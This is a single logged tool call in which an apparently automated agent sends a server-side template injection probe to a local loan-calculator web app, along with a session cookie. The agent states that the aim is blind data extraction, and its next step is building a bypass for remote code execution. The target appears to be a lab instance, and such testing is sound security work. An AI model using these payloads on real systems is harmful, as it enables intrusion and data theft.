# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; if 200+'6549' then ord() works enabling full blind value extraction via fixed-width encoding; if 500 then ord blocked; if 200+'49' then ord undefined returns empty","directly_call_identifier":"test_ord_function","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%print(ord('A'))%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"},"next_movements":[{"content":"绕过payload构造与RCE验证","id":"bypass_payload_rce","op":"doing"}],"server_name":""}
```

